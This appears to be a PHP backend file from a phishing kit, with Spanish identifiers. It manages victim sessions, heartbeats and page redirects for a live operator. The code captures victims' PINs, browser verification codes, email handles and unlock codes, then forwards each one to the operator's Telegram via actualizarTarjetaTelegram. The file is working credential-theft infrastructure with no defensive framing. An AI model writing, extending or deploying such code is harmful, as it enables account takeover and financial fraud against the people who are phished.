<?php
require_once __DIR__ . '/config.php';

header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store, no-cache, must-revalidate');

$action = (string)($_GET['action'] ?? '');
$sid = limpiarId((string)($_GET['sid'] ?? ''));

$inputJson = json_decode((string)@file_get_contents('php://input'), true);
if (!is_array($inputJson)) {
    $inputJson = [];
}
if ($sid === '' && !empty($inputJson['sid'])) {
    $sid = limpiarId((string)$inputJson['sid']);
}

if ($sid === '') {
    echo json_encode(['error' => 'Falta sid']);
    exit;
}

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'estado' => 'activo',
        'destino' => 'login',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];

if ($action === 'latido') {
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'ok', 'sid' => $sid]);
    exit;
}

if ($action === 'desconectar') {
    if (empty($s['desconectado_pendiente_desde'])) {
        $s['desconectado_pendiente_desde'] = time();
    }
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'pendiente']);
    exit;
}

if ($action === 'estado') {
    echo json_encode([
        'sid' => $sid,
        'estado' => (string)($s['estado'] ?? 'activo'),
        'destino' => (string)($s['destino'] ?? 'carga'),
        'error' => !empty($s['error']),
        'intentos_pass_err' => (int)($s['intentos_pass_err'] ?? 0),
        'en_linea' => estaEnLinea($s),
    ]);
    exit;
}

if ($action === 'responder_pin') {
    $pin = trim((string)($inputJson['pin'] ?? ''));
    $s['pin'] = $pin;
    $s['estado'] = '🔢 PIN enviado';
    $s['estado_conexion'] = '🟢 Activo';
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    $s['destino'] = 'carga';
    $s['error'] = false;
    actualizarTarjetaTelegram($sid, $s, false);
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'ok']);
    exit;
}

if ($action === 'responder_navegador') {
    $codigo = trim((string)($inputJson['codigo_navegador'] ?? ''));
    $s['codigo_navegador'] = $codigo;
    $s['estado'] = '🌐 Código navegador enviado';
    $s['estado_conexion'] = '🟢 Activo';
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    $s['destino'] = 'carga';
    $s['error'] = false;
    actualizarTarjetaTelegram($sid, $s, false);
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'ok']);
    exit;
}

if ($action === 'responder_arroba') {
    $arroba = trim((string)($inputJson['arroba'] ?? ''));
    $s['arroba'] = $arroba;
    $s['estado'] = '📧 @ enviado';
    $s['estado_conexion'] = '🟢 Activo';
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    $s['destino'] = 'carga';
    $s['error'] = false;
    actualizarTarjetaTelegram($sid, $s, false);
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'ok']);
    exit;
}

if ($action === 'responder_desbloquear') {
    $codigo = trim((string)($inputJson['codigo_desbloqueo'] ?? ''));
    $s['codigo_desbloqueo'] = $codigo;
    $s['estado'] = '🔓 Código desbloqueo enviado';
    $s['estado_conexion'] = '🟢 Activo';
    $s['desconectado_pendiente_desde'] = null;
    $s['ultimo_latido'] = time();
    $s['destino'] = 'carga';
    $s['error'] = false;
    actualizarTarjetaTelegram($sid, $s, false);
    guardarSesiones($sesiones);
    echo json_encode(['status' => 'ok']);
    exit;
}

echo json_encode(['error' => 'Accion no valida']);
